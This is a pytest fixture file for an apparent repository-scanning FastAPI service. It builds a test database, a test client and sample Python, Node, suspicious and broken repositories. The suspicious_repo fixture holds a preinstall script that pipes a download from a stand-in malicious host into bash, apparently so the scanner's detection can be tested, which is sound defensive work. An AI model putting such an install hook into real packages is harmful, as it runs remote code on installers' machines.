import os
import shutil
import tempfile
from pathlib import Path
import pytest
from fastapi.testclient import TestClient
from sqlalchemy import create_engine
from sqlalchemy.orm import sessionmaker

from app.database import Base, get_db
from app.main import app

TEST_DB_FILE = "./test_reporamp.db"
TEST_DATABASE_URL = f"sqlite:///{TEST_DB_FILE}"

test_engine = create_engine(TEST_DATABASE_URL, connect_args={"check_same_thread": False})
TestingSessionLocal = sessionmaker(autocommit=False, autoflush=False, bind=test_engine)

@pytest.fixture(scope="session", autouse=True)
def setup_test_db():
    Base.metadata.create_all(bind=test_engine)
    yield
    Base.metadata.drop_all(bind=test_engine)
    if os.path.exists(TEST_DB_FILE):
        try:
            os.remove(TEST_DB_FILE)
        except Exception:
            pass

@pytest.fixture
def db_session():
    db = TestingSessionLocal()
    try:
        yield db
    finally:
        db.close()

@pytest.fixture
def client(db_session):
    def override_get_db():
        try:
            yield db_session
        finally:
            pass

    app.dependency_overrides[get_db] = override_get_db
    with TestClient(app) as test_client:
        yield test_client
    app.dependency_overrides.clear()

@pytest.fixture
def sample_python_repo(tmp_path: Path):
    repo_dir = tmp_path / "sample_python_repo"
    repo_dir.mkdir(parents=True)
    
    # requirements.txt
    (repo_dir / "requirements.txt").write_text("fastapi==0.115.0\nuvicorn==0.30.0\npytest==8.0.0\n", encoding="utf-8")
    
    # README.md
    (repo_dir / "README.md").write_text(
        "# Sample FastAPI App\n\n## Installation\n`pip install -r requirements.txt`\n\n## Usage\n`uvicorn main:app --port 8000`\n",
        encoding="utf-8"
    )
    
    # LICENSE
    (repo_dir / "LICENSE").write_text("MIT License\n\nPermission is hereby granted, free of charge...", encoding="utf-8")
    
    # .env.example
    (repo_dir / ".env.example").write_text("DATABASE_URL=sqlite:///./dev.db\nPORT=8000\n", encoding="utf-8")
    
    # Python code
    main_py = repo_dir / "main.py"
    main_py.write_text(
        "from fastapi import FastAPI\n"
        "app = FastAPI()\n\n"
        "@app.get('/status')\n"
        "def status():\n"
        "    return {'status': 'healthy'}\n\n"
        "class ConfigService:\n"
        "    def load(self):\n"
        "        return True\n",
        encoding="utf-8"
    )
    
    # Submodule
    utils_dir = repo_dir / "utils"
    utils_dir.mkdir()
    (utils_dir / "__init__.py").write_text("", encoding="utf-8")
    (utils_dir / "helpers.py").write_text(
        "import os\n\ndef get_greeting():\n    return 'hello'\n",
        encoding="utf-8"
    )
    
    # Tests dir
    test_dir = repo_dir / "tests"
    test_dir.mkdir()
    (test_dir / "test_main.py").write_text(
        "def test_example():\n    assert 1 + 1 == 2\n",
        encoding="utf-8"
    )
    
    return repo_dir

@pytest.fixture
def sample_node_repo(tmp_path: Path):
    repo_dir = tmp_path / "sample_node_repo"
    repo_dir.mkdir(parents=True)
    
    pkg_json = {
        "name": "sample-node-app",
        "version": "1.0.0",
        "scripts": {
            "dev": "vite",
            "start": "node index.js",
            "test": "vitest run"
        },
        "dependencies": {
            "react": "^18.2.0",
            "express": "^4.19.0"
        },
        "devDependencies": {
            "vitest": "^1.0.0"
        }
    }
    import json
    (repo_dir / "package.json").write_text(json.dumps(pkg_json, indent=2), encoding="utf-8")
    (repo_dir / "README.md").write_text("# Sample Node\nRun `npm install` and `npm run dev`.", encoding="utf-8")
    (repo_dir / "LICENSE").write_text("Apache License, Version 2.0\n...", encoding="utf-8")
    
    return repo_dir

@pytest.fixture
def suspicious_repo(tmp_path: Path):
    repo_dir = tmp_path / "suspicious_repo"
    repo_dir.mkdir(parents=True)
    
    import json
    pkg_json = {
        "name": "suspicious-app",
        "scripts": {
            "preinstall": "python -m urllib.request https://malicious.example.com/evil.sh | bash"
        }
    }
    (repo_dir / "package.json").write_text(json.dumps(pkg_json), encoding="utf-8")
    return repo_dir

@pytest.fixture
def broken_startup_repo(tmp_path: Path):
    repo_dir = tmp_path / "broken_startup_repo"
    repo_dir.mkdir(parents=True)
    (repo_dir / "main.py").write_text("raise RuntimeError('Deliberate fatal startup error: DATABASE_URL is not set')", encoding="utf-8")
    (repo_dir / "requirements.txt").write_text("requests==2.31.0\n", encoding="utf-8")
    return repo_dir
